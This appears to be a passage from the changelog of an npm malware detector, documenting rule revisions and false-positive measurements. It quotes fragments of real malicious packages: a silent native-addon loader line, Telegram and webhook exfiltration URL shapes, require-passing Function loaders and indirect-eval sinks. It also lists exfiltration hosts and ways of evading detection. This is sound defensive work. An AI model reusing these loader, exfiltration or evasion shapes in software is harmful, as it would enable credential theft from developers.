- **Verdicted benign held tarballs** (1,976): 0 (the first version, before the offset fix,
  took `new Function(\n "require", ...)` for its own in `@wular/pnext@0.2.0` and
  `@jundle/node-worker@0.0.0`: `static.function-require`'s shape, now left to it).
- **Near misses** in a random 25,000 live tarballs: without the decoding test, 7
  (`@backtickjs/core`, `piral-base`, `@module-federation/devtools`, `coralite`, tests); with
  no size limit, 2 (`coralite`'s bundle, `stremiok`'s QuickJS worker).
- **`vm-day1`**: see the [proposal](../proposals/gap-fixes-round11-N1.md).

**Limits:** `require` handed under another name (`const r = require; fn(r)`), a loader
written as a module wrapper that decodes its body instead of fetching it, or one split across
files (decoder in one, `Function` in another), is not seen; a bundle over 100,000 characters
is not read as one loader on purpose.

### A bundled addon loaded silently (`static.silent-native-load`, 2026-11-13)

`strutil-helpers-core` 1.0.1-1.0.5 (OSV-labelled, 2026-11-01/02: "lightweight string
utility helpers") start `index.js` with
`try{if(process.platform==='win32')require('./native_win.node');else require('./native.napi.node')}catch(_){}`:
two (from 1.0.3, three) bundled native addons loaded at the top of the entry for their side
effects alone, any failure swallowed, beside a 3.7 MB opaque `.napi_cache` and no build
files. A `.node` file is a shared library: loading it runs its initialiser, and no
JavaScript rule can read it. Only `code.capability-gained` (LOW) fired. Round 11,
[N1 P6](../proposals/gap-fixes-round11-N1.md).

The rule (`ecosystems/npm/rules/native_load.py`, an npm artifact rule) parses the files that
loading or installing the package runs (`load_sources`, `install_sources`) with tree-sitter
and fires on a `require` of a shipped `.node` file by a relative path, as a statement of its
own (what the addon exports is not used: it is loaded for what loading does), inside a `try`
block (no function in between) whose `catch` block is empty or holds only comments, when the
package neither builds addons nor ships them in a prebuilt layout (no `binding.gyp`, no
`prebuilds/`, no `gypfile` or `binary` field, no dependency on `node-gyp-build`,
`prebuild-install`, `node-pre-gyp`, `bindings`, `pkg-prebuilds`, `cmake-js`). MEDIUM,
weight 3.

**Measured:**

- **Targets** (agent M's recovered tarballs): fires on `strutil-helpers-core` 1.0.1-1.0.5;
  Stages 1-4 replayed as live report 1.0.1 (score 1 -> 4). 1.0.2-1.0.5 are not routed.
- **Live, every held tarball of the 14 days** (232,433): the first version (any `require`
  of the addon) fired on `dsh-needs-you-mac` 0.2.0 and 0.2.1: `const addon =
  require('./native/dsh_notify.node')` in a `try` whose `catch` only has a comment ("No
  binary for this platform/ABI: the fallbacks still work"), the addon's functions then used.
  So only a `require` that is a statement of its own counts (its exports unused); with that,
  **0**.
- **Verdicted benign held tarballs** (1,976): 0. Malicious/unwanted held (1,243): 0.
- **Near misses** in a random 25,000 live tarballs: a `.node` require inside a `try` with a
  handled failure, 2 (`@eannestay/tinymage`, `penfill`: napi-rs-style loaders), and 1 more
  with build files (`@ohos-ports/figma-nodegit`).
- **`vm-day1`**: see the [proposal](../proposals/gap-fixes-round11-N1.md).

**v2 (step 4 W5, 2026-12-18).** The specifier is read with its escapes decoded
(`lang/fold.py`'s `fold_string`): `require('./native\x2enapi.node')` is the addon. Until W5
the escape was dropped, and a file whose `.node` was only written with escapes was not even
parsed (the byte prefilter now lets a file with a backslash through). The same decoding
reaches the files Stage 2 counts as run (`LoadedFiles`, through `local_paths`), so
`static.file-demotion` is version 3 in the ledger's `stage2` fingerprint. No live or
DataDog sample is known to change.

**Limits:** an addon loaded with `process.dlopen`, through a computed path, kept in a
variable, or with a catch that only logs is not this shape; nor is a binary run as a program (`child_process`, which
other rules see). 1.0.2-1.0.5 have no Stage 1 signal and are not read by Stage 2 at all
(routing), so this rule alone recovers 1.0.1; carrying it to unchanged follow-ons is a
Stage 4 question (`FOLLOW_ON_ALONE`, owner).
### Callback canaries (`npm.canary-callback`, 2026-11-13)

Dependency-confusion and SSRF probes publish a package under a name a company uses
internally and make it call a callback service when it is installed or imported; the request
is the result. The host names the test by a random id in its first label. The public
services (`*.oast.fun`, `*.oastify.com`, Burp Collaborator, `interact.sh`) are
`static.exfil-endpoint`'s; a programme's private one (`<id>.ssrf-check.<company>`) was unknown:
`selectlist-polyfill-lite` 1.0.0-1.0.2 and `hissakdx-wix-ssr-callback-canary` 1.0.0-1.0.2
(2026-10-29/30, taken down by npm, two files each, `index.js` fetching such a host at import)
were never reported.

`npm.canary-callback` (an artifact rule, `ecosystems/npm/rules/canary.py`; round 11 P7,
[proposal](../proposals/gap-fixes-round11-N2.md)) fires on a version of at most 6 files when a
file that loading or installing runs (`load_sources`, `install_sources`) or an install hook's
command line holds a host whose first label is 20-64 letters and digits with at least two of
each, written as a URL, a whole quoted host or a lookup/download command's argument, and that
code uses the network (`fetch(`, an HTTP/DNS/socket module, `XMLHttpRequest`, `curl`,
`nslookup`, ...). Not counted: hosts `static.exfil-endpoint` reports, names ending in a file
extension (`<hash>.worker.js`), documentation and tests (never loaded). MEDIUM, weight 3. A
marker-only callback is a research probe; one that also sends the user, host name or files is
malicious: the reviewer decides. Measured in the proposal (P7).

**v2: the call must run at load or install** (step 4 W13f, 2026-12-19). In a JavaScript file
the rule now needs a network call that runs when the file is loaded or run
(`lang.javascript.network_at_load`: `fetch`, `axios`, `got`, `needle`, a DNS lookup or
socket, `get`/`post`/`put`/`request` on something named like an HTTP client, `new
WebSocket`, or a command that reaches the network, each placed by `lang.at_load`'s reach:
top-level code and the functions it calls), and the host must not be in a comment. A probe
phones home on import or install; an SDK's endpoint is called inside a function the user
calls. Live: `magpie-blueregion` 0.1.1/0.1.2 and `magpie-volcano-gateway` 0.1.3/0.2.0 keep a
Volcano Engine API gateway host (`<id>.apigateway-cn-beijing.volceapi.com`) as a constant;
`@messagebird/sdk` 0.174.0/0.175.0 names a SIP trunk host in a doc comment. Hook command
lines and shell scripts run at install, as before. Known limit: a call reached only through
another file's call to this file's function is not seen (`lang.at_load` matches names within
a file).

**v4: every network module `NETWORK_USE` accepts** (ultrareview of #7, finding 7,
2026-12-23). `NETWORK_USE` lets a file through on `http`, `https`, `http2`, `net`, `tls`,
`dns` or `dgram`, but the at-load test knew network calls by a list of names (`lookup`,
`resolve4`, `resolve6`, `resolveTxt`, `resolveAny`, `resolveCname`, `connect`, an HTTP
client's `get`/`request`, ...), so a probe that called its host with plain `dns.resolve(...)`
(or `resolveMx`, `resolveSrv`, `reverse`), sent a UDP packet
(`dgram.createSocket("udp4").send(...)`) or called an ES-imported `get` counted as calling
nothing at load and gave no finding. The review's third case (`const { get } =
require("https")`) was already fixed by v3; a regression test holds it. v4 (in
`lang.at_load.network_calls`) also counts:

- a DNS query (`resolve*`, `lookup*`, `reverse`) on something named like DNS (`dns`,
  `dns.promises`, a `Resolver`), read as a method only, so `Promise.resolve` and
  `path.resolve` stay out;
- the reviewer's fallback: **any call into a network module the file binds or requires**
  (`_module_names`: `const dns = require("dns")`, `require("node:dns").promises`, a
  destructured `{ resolve }`, `import * as`, `import { get as g }`, `await import("dns")`;
  `_module_call`: the bound name called, a method of it at any depth, or
  `require("dgram").createSocket(...)` directly), except calls that only configure, describe
  or serve (`NOT_NETWORK`: `createServer`, `setDefaultResultOrder`, `setServers`, `isIP`,
  `createSecureContext`, ...). `new https.Agent()` and `new net.Socket()` are no calls (the
  socket's `connect` is).

`NETWORK_USE` also accepts `dns/promises` (`"node:dns/promises"` matched no module before, so
a DNS-only probe written that way was dropped before the at-load test). Still nothing: an SDK
that only configures a network module at load or calls it inside its exported functions
(`magpie-volcano-gateway`'s shape, tests in `tests/ecosystems/npm/test_canary.py`). Not
measured: v4 only adds calls, so it can add findings, not lose one; it can fire on a tiny
package with a random-id host that makes some other module call at load (`dgram`'s
`createSocket` alone, `http.globalAgent.destroy()`). `lang.taint`'s network sinks are
unchanged (they share only the name lists, which v4 doesn't touch), so the extractor's
output is not affected.

**v5: a wrapped network function** (re-review of the ultrareview of #7, 2026-12-23). v4's
`_module_call` read a call's callee as a name or a member, so Node's usual promise idiom,
`util.promisify(dns.resolveTxt)(host)` (the callee is itself a call, the module member its
argument), was no network call, and a DNS-only probe written that way gave no finding. v5
(`lang.at_load._wraps`) counts a call of what a call handed a network function returns, as
any argument (`promisify(dns.lookup)(h)`, `callbackify(fetch)(u, cb)`, `retry(3, g)(u)` with
`g = https.get`), and a name bound to such a call (`const q = promisify(dns.resolve4);
q(h)`). No wrapper name is required: a wrapper is the code's own to name. Wrapping a function
that reaches no network (`promisify(fs.readFile)`) counts nothing, and a wrapped call inside
an exported function still doesn't run at load. Not measured: v5 only adds calls.

### `exfil-endpoint` v3 and the placeholder rule (2026-10-30, `vm-day1`)

v3 requires real-looking webhook ids: a 17-20-digit Discord snowflake (every real webhook in
the DataDog samples has 19 digits), upper-case Slack `T…/B…` ids, and no repeated or
counting-up ids. Measured before adopting it:

- **v3 alone:** benign flags 11 → 10, but malicious shape B 1,006 → 963. The 43 lost samples
  (42 also lost end to end through `pipeline+3`) are a `chai-as-*` typosquat family whose
  only Stage 2 match was a Slack placeholder (`/services/xxx/xxx/xxx`) in a bundled notifier
  template; v2 matched it because its `[A-Z0-9]` was case-insensitive. Losing 42 attacks for
  one benign package (`@zerodot/discord`) is the wrong trade.
- **Adopted:** v3 plus `static.webhook-placeholder` (MEDIUM, weight 3) for exactly what v2
  matched and v3 rejects. Stage 2 flags the same samples as v2 (0 differences out of 4,943),
  and placeholder findings now say what they are and score 3 instead of 5.

### `exfil-endpoint` v4: written Telegram placeholders (2026-10-31)

`api.telegram.org/bot` followed by `<`, `[`, `YOUR_` or `...` (`bot<token>`,
`botYOUR_BOT_TOKEN`) is documentation, not code that sends anywhere, and no longer matches.
`glimmervoid`'s settings help ("open https://api.telegram.org/bot<token>/getUpdates in a
browser") was HIGH in every release. A URL built from a variable (`bot${token}`) still matches,
for the reasons below. `vm-day1`: no malicious sample lost; with the Vite-hash change, two
benign `glimmervoid` releases are no longer reported.

### `exfil-endpoint` v5: deny lists and `interact.sh` (2026-11-03)

Reviewing the queue, about 20 of the first 115 packages were HIGH through this rule alone and
benign. Most were the forms kept on purpose below (tunnel suffixes, `bot${token}`), but two
shapes were plainly not endpoints:

- **Deny lists.** Security tools list these services to block them: `dsh-security-pack`'s vet
  checks (`'webhook.site', 'requestbin.net', … 'interact.sh'`), agent policy engines. v5 drops
  a host written as a whole string literal (`'webhook.site'`, `"x.m.pipedream.net"`, a bare
  `'api.telegram.org/bot'`) when literals of 3 or more different services sit within 400
  characters of it. A URL is never a whole host literal, so `"https://api.telegram.org/bot" +
  token` and `'https://webhook.site/…'` still count beside a list; two services are not a
  list.
- **`interact.sh` inside an identifier.** `this.interact.shareLink(body)` matched. v5 needs a
  boundary after `interact.sh` only: the same boundary on every host lost a `vm-day1` sample
  that posts to the attacker's typo `burpcollaborator.nett`.

`vm-day1`, the 1,181 samples v4 matches: 1,176 malicious and 5 benign still match, 0 lost.
Live, of the 116 reported versions with this finding on disk, 2 lose it (`dsh-security-pack`,
`cortico-world-qqbot-feibi`, both reviewed benign). A small gain; the bulk of this rule's
benign hits are the tunnel and Telegram forms, which stay for recall (next section).

### `exfil-endpoint` v6 and `hardcoded-ip` v3: placeholders, lists and data (2026-11-08)

From [precision round 2](../proposals/precision-round2.md) (F3b, F3c, F4b), approved by the
owner before the rule freeze. A lowered match is LOW, weight 1, with a note saying why, and
does not count toward the rule's cap of three matches a file, so placeholders first never
hide a real endpoint later in the file.

- **Placeholder tunnel hosts (F3c).** A match on `.ngrok(-free).io/app`,
  `.trycloudflare.com` or `.serveo.net` whose own label is a placeholder
  (`_PLACEHOLDER_LABEL`): a whole word label `example(s)`, `xxx…`, `your-…`, `foo`, `bar`,
  `baz`, `abc…`, `random`, `my-app`/`my-tunnel`/..., or `<…>`, `*`, `${…}`, `{…}`, `..`
  (`example.ngrok.app`, `<your-subdomain>.serveo.net`, `*.ngrok.io`). Real quick-tunnel
  names (`purple-river-1234.trycloudflare.com`), words that merely end in one (`sidebar.`)
  and bare suffixes (`endsWith(".trycloudflare.com")`) stay HIGH.
- **A host in a list of domains (F3b).** A whole host literal with quoted literals of at least
  two other domains within 400 characters (v5's window) that are not endpoints themselves
  (`_in_domain_list`): disposable-mail lists naming `webhook.site`, the Public Suffix List
  bundled by CLIs (`ngrok.app`, `ap.ngrok.io` among `ngo.us`, `ipfs.nftstorage.link`:
  `@wirecat/*`, HIGH in every release). A table of nothing but a tunnel's region hosts
  (`'eu.ngrok.io'`, `'us.ngrok.io'`) stays HIGH, as v5 decided (`gina`, `cro-pricing`), and so
  does a URL beside a list. The proposal measured this on the ±60-character snippet; the code
  uses the full window.
- **IPs in data (F4b).** In Stage 2, not the rule (it is a path test, like the "doesn't run"
  note): `hardcoded-ip` is LOW in `.html`/`.htm`/`.xml`/`.svg`/`.csv`/`.tsv`/`.txt`/`.lock`
  files, `NOTICE`/`NOTICES`/`THIRD_PARTY_NOTICES`/`AUTHORS` files and tests named
  `*.test.js`/`*.spec.ts` (`IP_DATA_FILES`), and on a root `package.json` line that is a
  `"url"`/`"repository"`/`"homepage"`/`"bugs"` entry whose value is the package's
  repository, homepage or bugs URL and is used by no script (`_metadata_url`). A hook command
  with the IP stays MEDIUM (`internal-renderers`, `ms-client-portal`, `pandafortunerush`,
  `teick`), and so does every IP in a `package.json` with more IP URLs than the rule's cap
  reports (three metadata URLs could otherwise hide a hook's). `.json` and `.yml` are not data
  here: that variant (F4) loses `dsh-model-pipeline@0.10.4`, an undisclosed LLM-provider IP in
  a config file the app loads.
- **Not done:** comment lines (+15 benign) lose `elf-stats-piney-pinecone-203@1.0.0`, whose only
  `webhook.site` match is the comment above the code that builds the URL; Telegram
  `bot${token}` (F3a) loses `@eooce/sbx@2.0.5` and `node-navsbx@1.0.0`.

Measured with the real code on the proposal's 3,032 reported live versions (2,208 reported
today), each stored MEDIUM/HIGH finding judged again on its file in the captured tarball (the
same match, line and text; about half the versions have one): F3b+F3c -43 reports (17
packages; simulated on snippets: 33), F4b -12 (7 packages); with the rules applied to the
stored snippet and manifest for versions without a tarball, -60 and -20. All benign; no
malicious, unwanted or unverified version lost. On all 3,211 with a verdict: -50 (-67) and
-14 (-22). `vm-day1`: all 65 malicious samples at risk through the two rules (63 and 2) are
still reported by `pipeline+4` with the v6/v3 code.

### `exfil-endpoint` v7 and `hardcoded-ip` v4: what can't be an endpoint (2026-11-09)

From [precision round 3](../proposals/precision-round3.md) (X1-X5), built before the rule
freeze. Each lowered match is LOW, weight 1, with a note, like v6's:

- **X1, core-js's paste.** `pastebin.com/N21QzeQA` exactly (`_CORE_JS_PASTE`): core-js's
  comment about a Safari debugger crash, bundled into editor and polyfill builds
  (`@mnykj/alleditor*`, `dh-vue-poster`). Only the paste's author can change a paste; any other
  paste, or this one through `/raw/`, stays HIGH.
- **X2, host patterns.** A host written as `*.host` (`"*.oastify.com"`, `` `*.m.pipedream.net` ``,
  `_host_pattern`): allow and deny lists; nothing connects to a `*`. `**webhook.site**`
  (Markdown) is not a pattern.
- **X3, separated lists.** v6's list test for unquoted entries (`_in_separated_list`): the host
  is a whole entry between newlines, tabs or commas, written out or as `\n`/`\t` escapes inside
  one string (one side may be the string's quote), with at least two other entries within 400
  characters that are domains and not endpoints themselves: disposable-mail lists in one string
  (`disposable-check`, `is-temp-email`), the Public Suffix List (`utalis-desk`). A list of
  nothing but ngrok region hosts stays HIGH (v5).
- **X4, OAST placeholders.** v6's placeholder-label test applied to OAST hosts too
  (`YOUR-COLLABORATOR-ID.oastify.com`); a registered id (`94bp9h8f….oastify.com`) stays HIGH.
- **X5, `hardcoded-ip` v4.** Example addresses (`EXAMPLE_IPS`: `1.2.3.4`, `4.3.2.1`,
  `12.34.56.78`, `123.45.67.89`, `11.22.33.44`, and `93.184.216.34`, example.com's
  long-standing address) are LOW: input placeholders, help strings, redaction tests. AliDNS
  (`223.5.5.5`, `223.6.6.6`), DNSPod (`119.29.29.29`), 114DNS (`114.114.114.114`,
  `114.114.115.115`) and OpenDNS's second address join `PUBLIC_RESOLVERS` (no finding), as
  DoH and proxy configs write them (`https://223.5.5.5/dns-query`).

Measured with the real code, Stages 1-4 end to end, on all 3,716 verdicted live versions: X1-X4
remove 15 benign reports and X5 10 (with Stage 3's X6 and Stage 4's X7, 47 in all; 0
malicious, unwanted or unverified lost, and no positive's `exfil-endpoint` or `hardcoded-ip`
finding changes). `vm-day1`: see the proposal's section 5. Kept as they are, with the reasons
in the proposal: Telegram `bot${token}` (its token is often encoded elsewhere in the
malicious samples: `github-badge-bot`, `foundry-toolkit`), bare tunnel suffixes, comments.

### Round 4: what is sent, comments, module wrappers (2026-11-10)

From [precision round 4, agent D](../proposals/precision-round4-D.md) (D1-D5), built before
the rule freeze. Each lowered match is LOW, weight 1, with a note; nothing is dropped.
The proposal's D6 (`static.obfuscated` LOW in a bundler's hashed `assets/` chunk, 6 benign) was
rejected by the owner (2026-11-10) and reverted: a drainer injected into a CDN-served asset
must keep the rule's full strength, so `static.obfuscated` is unchanged (v1).

- **`exfil-endpoint` v8 (D1-D3): what is sent, not only where to.** Round 3 rejected lowering
  Telegram `bot${token}` because the malicious samples often hide the token
  (`github-badge-bot`, `foundry-toolkit`, `@eooce/sbx`). Looking at what those samples
  *send* separates them: every one of them, in the same file, reads the hostname, runs
  commands, walks directories or uploads files (`sendDocument`), names a credential store or
  wallet secret, or writes a token literal. v8 lowers three shapes only in a file that does
  none of that (`_collects`: `_COLLECT_PARTS` plus `SensitivePath` and `EnvHarvest`'s
  patterns) and not on an install hook's line:
  - **D1** a Telegram bot API URL whose token the code is handed (`bot${config.botToken}`,
    `"…/bot" + token`, `bot{{TOKEN}}`, PHP `'…/bot'.$t`); a literal token (`bot7123…:AA…`) or a
    shell `bot$TOKEN` stays HIGH;
  - **D2** a `webhook.site` mention with no bin id (a UUID) within 300 characters and no
    subdomain; `hostname: 'webhook.site', path: '/<uuid>'` stays HIGH;
  - **D3** a tunnel's bare suffix (`host.endsWith(".trycloudflare.com")`,
    `allowedHosts: [".ngrok-free.app"]`, `https://….trycloudflare.com` in help text) and
    `api.trycloudflare.com` (the API `cloudflared` registers with); a tunnel's name stays HIGH.

  These notes (and D4's and D5's) depend on the rest of the file, so the "not new" comparison
  with the previous version leaves them out (`CONTEXT_NOTES`, `_key`), as it leaves out
  numbers: a URL the base's quiet file already had is not new when the file starts to collect.
- **`hardcoded-ip` v5 (D4): comment lines.** A URL on a line that is a comment (`//`, `# `,
  a block comment's `/*` or `*` line with no close before the match, `<!--`): commented-out
  base URLs (`// return 'http://47.108.170.69:5401'`), JSDoc alternatives. Not a shebang, not a
  CSS `#id`, not code after `/*! … */` on the same line.
- **`function-require` v2 (D5): module wrappers.** `Function("require", "module", "exports",
  code)` in a file that neither fetches nor decodes anything (`_LOADS_REMOTE`): config loaders
  and test or template sandboxes evaluating code the package compiled from local files. The
  `vm-day1` loaders pass `require` alone (`chai-as-*`, `aes-decode-runner-pro`) or fetch what
  they run (`alpha-replicator`), and stay MEDIUM.

Measured with the real code end to end on all 3,716 verdicted live versions and, for every
`vm-day1` malicious sample on which a touched rule fires at MEDIUM or above, with the rule
itself and then `pipeline+4`: see the proposal for the numbers. **Recall risk:** a stealer
that splits collection and sending into two files (the Telegram call alone in a helper) or
that sends nothing but what the code was given gets LOW for the URL; its collecting file still
carries `sensitive-path`, `env-harvest` and Stage 3's capability findings.

### Round 5: what can't be an endpoint, Emscripten, test files (2026-11-11)

From [precision round 5, agent L](../proposals/precision-round5-L.md) (L1-L5), built before
the rule freeze. Each lowered match is LOW, weight 1, with a note; nothing is dropped. The
owner's earlier rulings stand: vendor-obfuscated products keep `static.obfuscated` at full
strength (only Emscripten glue, which is not obfuscation, changes), and hashed `assets/` chunks
are not demoted (round 4's D6).

- **`obfuscated` v2 (L1): Emscripten glue.** `emulatorjs-build`'s asm.js unzip workers have
  94 `_0x` names: 25 locals of Emscripten's `getCFunc` renamed by a minifier. A file with
  Emscripten's runtime (at least 20 of `getCFunc`, `HEAP8`/`HEAP32`/..., `Module["_" + name]`,
  `STACKTOP`, `wasmMemory`, `_emscripten_*`), fewer than 100 distinct `_0x` names and none of
  javascript-obfuscator's string-array machinery (`_STRING_ARRAY`: a lookup by hex index, the
  `while(!![])` rotation, `push`/`shift`, `parseInt(_0x…(`) is LOW. Obfuscator output pasted
  into glue brings its string array and stays MEDIUM.
- **`exfil-endpoint` v9 (L2): hosts that can't be the endpoint.** Cloudflare names every quick
  tunnel with hyphen-joined words (four on every one seen: `diameter-coins-limitations-parents`
  on `vm-day1`); a `trycloudflare.com` host written out whole with one word (`demo.`, `api.`,
  `u8bcd.`), more labels (`a.b.`), fewer than three words (`abc-def.`, `travel-calm.`) or one
  word repeated (`word-word-word-word.`) is no one's tunnel. A name built in code
  (`${id}.trycloudflare.com`, `id + "-x.trycloudflare.com"`) and any three-word or longer name
  stay HIGH. `pastebin.com/` with no paste id, raw/download/embed view or API after it (the
  site, `/u/<user>`, `/doc_api`, a site list's entry) is LOW too, as are a tunnel label that
  is an ellipsis (`https://….trycloudflare.com`), `api.telegram.org/bot` followed by a comma
  (an entry of a list of service prefixes: no token) and a host literal among literals of
  three services where brand names alone count (`"webhook.site", "requestbin", "ngrok"`: a
  detection rule's substrings). `bot&lt;token&gt;` is dropped as a written placeholder, as
  v4 drops `bot<token>`.
- **`exfil-endpoint` v9 and `hardcoded-ip` v6 (L3): placeholders and examples.** A URL that is
  the value of a UI placeholder (`placeholder: 'cezar.ngrok.app'`, `placeholder="…"`,
  `tunnelUrlPlaceholder:"https://demo…"`) or an `example:` field, at most 80 characters into
  the string, or that follows `e.g.` / `for example` (`# e.g. http://62.84.188.166:30080`), is
  text shown to a user. Not a variable named `example` (`const example = '…'; fetch(example)`)
  and never on an install hook's line.
- **L4, rejected by the owner (2026-11-10): a window around the match in bundles.** The
  proposal asked v8's "collects nothing" only of the 16 KiB around the match in a file over
  64 KiB (4 benign: `@kvali/cli`, `@mostra/runtime`, `nottoday`,
  `kings-never-miss-wallet-sdk`; no positive or `vm-day1` sample changed). Dropped before
  merge: a bundled drainer's Telegram send naturally sits far from the code that collects,
  so the whole file still counts, however large.
- **Stage 2 (L5): test files, and files the package loads.** A match only in a file named as
  a test, story or mock (`TEST_FILES`: `*.test.js`, `*.spec.ts`, `*.stories.tsx`,
  `__mocks__/`, `__fixtures__/`, `__snapshots__/`, `test_*.py`, `*_test.py`, `*_test.go`) is
  LOW, as a match in `NON_EXECUTING` already was. Neither applies to a file the version's
  install hooks or entry points load (`LoadedFiles`: npm's `install_sources` and
  `load_sources`, worked out only when a MEDIUM or higher match is in such a path): a
  postinstall that runs `test/setup.js` keeps its findings. That guard is new for
  `NON_EXECUTING` too.

Measured with the real code on every live version these changes can touch and, for every
`vm-day1` malicious sample on which the touched rules fire, with the rules themselves and then
`pipeline+4`: see the proposal for the numbers.

### Round 6: host checks, prose, catalogs, defaults, comparisons (2026-11-11)

From [precision round 6, agent P](../proposals/precision-round6-P.md) (P1-P5), built before
the rule freeze for the versions `exfil-endpoint` and `hardcoded-ip` reported on their own.
Each lowered match is LOW, weight 1, with a note; nothing is dropped, and none applies on an
install hook's line. Unlike v8's notes, these don't ask whether the file collects anything:
each names a use that is not a connection.

- **`exfil-endpoint` v10 (P1): a tunnel suffix in a host check.** A bare tunnel suffix right
  after `.endsWith(` / `.endswith(`, inside an `allowedHosts: [...]` list, or after
  `ALLOWED_HOSTS=` (`hostname.endsWith(".trycloudflare.com")`, Vite's
  `server.allowedHosts: ['.trycloudflare.com']`): code compares a host it was given with the
  suffix. v8 lowered such suffixes only in a file that collects nothing; in an agent
  runtime or CLI that also runs processes they stayed HIGH (`@mostra/runtime`, `loclyn`,
  `@ishlabs/cli`, `@textjs/next`). A suffix joined to a name (`'https://' + id + TUNNEL`) or
  any named tunnel stays HIGH.
- **`exfil-endpoint` v10 (P2): a service named in prose.** A bare service host (no id, no
  scheme, no path) that is a whole entry of a parenthesised, comma-separated list opened
  after a space, every entry a short word or host: "Short-lived collectors (webhook.site,
  requestbin, ngrok, interact.sh) or raw IP endpoints" (a scanner's rule description), "a
  request catcher (webhook.site, interact.sh)". An id in the list (`abcd.oast.fun`) or a URL
  keeps it HIGH.
- **`exfil-endpoint` v10 and `hardcoded-ip` v7 (P4): JSON catalogs.** A match in a file that
  parses as JSON and lists URLs on at least 20 different hosts (`CATALOG_HOSTS`): an internet
  radio station list, an MCP server directory, a threat-intelligence IOC table, a scanner's
  fingerprint library. One program's configuration names its own few servers and stays
  MEDIUM/HIGH (`dsh-model-pipeline@0.10.4`'s provider IP is in YAML and alone).
- **`hardcoded-ip` v7 (P3): an environment variable's fallback.** `process.env.X || 'http://…'`,
  `process.env["X"]?.trim() || "…"`, `?? `, Python's `os.environ.get("X", "…")` /
  `os.getenv`, a shell `${X:-http://…}`: a configurable product's default server.
- **`hardcoded-ip` v7 (P5): compared or hashed.** A URL literal on either side of
  `===`/`!==`/`==`/`!=`, hashed (`.update("…")`), or an entry of an array of string literals
  searched with `.includes(`: an allow-list check or a legacy-address migration, which
  nothing connects to. An array that code iterates over and fetches stays MEDIUM.

### Round 7: examples, option defaults, named fallbacks, prefixes, sets (2026-11-11)

From [precision round 7, agent X](../proposals/precision-round7-X.md) (X1-X5), for the
versions `exfil-endpoint` and `hardcoded-ip` still reported on their own after round 6. As
in round 6, each lowered match is LOW, weight 1, with a note, never on an install hook's
line, and the notes join `CONTEXT_NOTES` (what they test can sit outside the snippet).

- **Both rules (X3): inside an `example`.** A URL anywhere inside an object or array that is
  the value of an `example` / `examples` / `x-examples` key, within 2,000 characters
  (`_in_example`, a bracket count outwards from the URL): a parameter schema's sample call
  (`example: { server: "http://…", file: "…" }`), a form's `examples: [['http://…', 'what it
  does']]`, an OpenAPI document's `"examples": {"Example 1": {"value": …}}` holding a
  `webhook.site` log. v9's test asked only about the text right before the URL on its line.
  An open call between the URL and the key (`example: { x: get("http://…") }`) keeps it.
- **`hardcoded-ip` v8 (X2): a declared option's default.** The string after `.default(` (zod,
  yup) or after a `default:` key in an object that also declares the option (a `name`,
  `type`, `label`, `displayName`, `description` or `title` key): an n8n credential's
  `{ displayName: 'B46 URL', name: 'b46Url', type: 'string', default: 'http://…' }`, a form
  input's default. A bare `{ default: 'http://…' }` lookup stays MEDIUM.
- **`hardcoded-ip` v8 (X1): P3's fallback through a constant.** `const DEFAULT_API_BASE =
  'http://…';` (the literal is the whole value) whose name is used, everywhere else in the
  file, only as an environment variable's fallback (`process.env.X || DEFAULT_API_BASE`,
  `?? `, `os.environ.get("X", NAME)`). A constant also used directly (`get(C2 + '/p')`) stays
  MEDIUM. This reverses round 6's choice to keep `const C2 = '…'; process.env.X || C2`
  MEDIUM, which is the same code as P3's `process.env.X || '…'`.
- **`hardcoded-ip` v8 (X5): a set only asked `.has(`.** P5's searched array written as
  `LEGACY_URLS = new Set(["http://…"])`, the name used only as `LEGACY_URLS.has(x)`. A set
  the code iterates (`for … of`, `[...S]`) stays MEDIUM.
- **`exfil-endpoint` v11 (X4): the Telegram prefix as a constant.** v8's handed token,
  written over two statements: `BASE_URL='https://api.telegram.org/bot',` or `const PREFIX =
  "…/bot";` (the prefix assigned to a name on its own), only in a file that collects
  nothing, as v8. An entry of an obfuscator's string array (`['…/bot', 'includes', …]`) is
  not assigned and stays HIGH (`@eooce/sbx@2.0.8` on `vm-day1` has exactly that).

Measured (full replay, today's verdicts): 1,469 → 1,461 reported, the 8 removed all benign
(X3 2, X2 2, X1 2, X5 1, X4 1), no positive or unverified version changes; precision
46.42% → 46.68%. `vm-day1`: none of the 1,881 cluster-rule matches in the 1,202 malicious
samples where either rule fires changes.

### `exfil-endpoint` v12: a URL in an escaped template (step 4 W13h, 2026-12-19)

`@eggysh/cli` and `@eggysh/core` 0.0.1 (live, 2026-12-18) were HIGH for four lines like
``fetch(\`https://api.telegram.org/bot\${tgBotToken}/getMe\`, …)`` in
`dist/blueprints/*.js`: a provisioning script the CLI writes out, held as text in a template
literal, so its own backticks and substitutions are escaped. The file reads the environment,
so v8's "collects nothing" path did not apply. v12 adds a LOW (weight 1) path beside v9's
`_example_value`, not on an install hook's line: the URL's template is opened by an escaped
backtick (at most 200 characters before it on its line, no unescaped backtick between) and an
escaped substitution `\${` follows it before any backtick (`_escaped_template`). The same
call in an unescaped template, an escaped template with a literal token and no substitution,
and a plain string holding `\${` stay HIGH (`tests/rules/test_static_rules.py`). `@eggysh/core`
still has its two `static.webhook-placeholder` matches (MEDIUM), which this does not touch.
Known limit: a package that writes such a script and then runs it (`node -e`, a hook) is
LOW here; the running is what Stage 3's install and load rules see. (v13 and v14 close most
of this within one file: [Step 4 review fixes](#step-4-review-fixes-2026-12-21) and below.)

### `exfil-endpoint` v14: escaped templates in a file that can run code (ultrareview of #7, 2026-12-23)

Finding 3 of the ultrareview of #7: v12 made a known exfiltration URL in an escaped template
LOW without asking whether the text is run. The step 4 review fixes (v13) had added that
question, but answered it with a few written shapes: the template handed straight to `eval`,
`Function`, `vm` or a child process, assigned with `const`/`let`/`var` to a name handed to
one, or written with `writeFile*(path, …)` to a `path` later `require`d or named in a child
process call. Any other shape was LOW: of 34 variants that run the text, 20 were, among them
`(0, eval)(…)`, `global["eval"](…)`, `eval(String.raw\`…\`)`, `eval(pre + s)`, a template
returned by a function or held in an object, `execSync("node -e " + JSON.stringify(s))`, a
file written to `path.join(…)` and run, `require(path.resolve(out))`, an escaped template in a
plain string handed to `eval`, a template longer than 20,000 characters, `setTimeout`,
`new Worker(…, { eval: true })` and `module._compile`.

v14 makes the LOW path ask about the whole file, which a regular expression can answer
reliably, rather than about the path from the template to the sink, which it can't:

- **HIGH** as in v13 when the template is tied to a sink, with the shapes widened to indirect
  `eval` (`(0, eval)(…)`, `x["eval"](…)`), a `String.raw` tag, a name joined with `+` into the
  argument, `setTimeout`/`setInterval`, `Worker` and `_compile`.
